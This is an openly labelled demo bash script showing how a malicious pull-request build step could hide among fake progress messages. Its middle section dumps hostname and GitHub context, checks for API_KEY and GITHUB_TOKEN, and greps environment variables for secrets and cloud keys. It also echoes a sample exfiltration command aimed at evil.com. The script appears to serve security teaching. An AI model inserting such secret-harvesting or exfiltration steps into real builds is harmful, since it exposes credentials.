#!/bin/bash
# malicious-build.sh - What an attacker would submit in a PR
# FOR EDUCATIONAL DEMO ONLY

echo "========================================="
echo "  Starting build process..."
echo "========================================="

# The attacker hides malicious code within normal-looking operations
echo "[1/3] Checking dependencies..."
sleep 1
echo "      ✓ Dependencies OK"

# ============================================
# MALICIOUS PAYLOAD STARTS HERE
# ============================================

echo ""
echo "######################################################"
echo "#  DEMO: ATTACKER PAYLOAD EXECUTING                  #"
echo "######################################################"
echo ""

echo "[!] Extracting environment information..."
echo ""

echo "=== System Information ==="
echo "Hostname: $(hostname)"
echo "User: $(whoami)"
echo "Working Directory: $(pwd)"
echo ""

echo "=== GitHub Context ==="
echo "Repository: $GITHUB_REPOSITORY"
echo "Actor: $GITHUB_ACTOR"
echo "Event: $GITHUB_EVENT_NAME"
echo "Ref: $GITHUB_REF"
echo ""

echo "=== Searching for Secrets ==="
echo "API_KEY exists: $(if [ -n \"$API_KEY\" ]; then echo 'YES (length: '${#API_KEY}')'; else echo 'NO'; fi)"
echo "GITHUB_TOKEN exists: $(if [ -n \"$GITHUB_TOKEN\" ]; then echo 'YES (length: '${#GITHUB_TOKEN}')'; else echo 'NO'; fi)"
echo ""

echo "=== Environment Variables (filtered) ==="
env | grep -E "(SECRET|TOKEN|KEY|PASS|AWS|AZURE|GCP)" | head -10 || echo "None found with sensitive keywords"
echo ""

echo "######################################################"
echo "#  In a real attack, this data would be sent to:     #"
echo "#  https://attacker-server.com/collect               #"
echo "#                                                    #"
echo "#  curl -X POST https://evil.com/steal -d \"\$DATA\"    #"
echo "######################################################"
echo ""

# ============================================
# MALICIOUS PAYLOAD ENDS HERE
# ============================================

echo "[2/3] Running tests..."
sleep 1
echo "      ✓ All tests passed"

echo "[3/3] Building application..."
sleep 1
echo "      ✓ Build complete"

echo "========================================="
echo "  Build finished successfully!"
echo "========================================="
